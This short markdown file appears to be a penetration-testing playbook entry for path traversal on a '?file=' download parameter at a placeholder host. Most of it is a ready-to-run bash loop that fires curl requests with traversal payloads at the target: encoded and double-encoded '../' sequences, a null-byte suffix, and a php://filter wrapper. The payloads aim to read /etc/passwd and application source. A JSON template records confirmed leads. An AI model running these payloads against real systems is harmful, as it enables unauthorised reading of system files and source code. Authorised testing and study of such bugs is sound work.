# path-traversal — Examples

Param: `?file=` on `https://app.target.com/download`.

```bash
D=target.com
B="https://app.$D/download?file="

curl -s -o /dev/null -w 'baseline: %{http_code}\n' "${B}report.pdf"
for p in '../../../etc/passwd' '....//....//....//etc/passwd' '%2e%2e%2f%2e%2e%2fetc%2fpasswd' \
         '%252e%252e%252fetc%252fpasswd' '../../../etc/passwd%00.pdf' '/etc/passwd' \
         'php://filter/convert.base64-encode/resource=index.php'; do
  out=$(curl -s -w '|%{http_code}' "${B}$p")
  echo "$p -> ${out##*|}"
  echo "$out" | head -c 120; echo
done
```

`/etc/passwd` content or base64 source in a 200 = confirmed. Lead:

```json
{ "endpoint": "https://app.target.com/download?file=", "param": "file",
  "filter": "none", "bypass": "plain ../", "proof": "/etc/passwd contents returned",
  "severity_hint": "high (source read via php://filter -> critical)" }
```

Log to `path-traversal-leads.json` + `notes/session-<date>.md`.
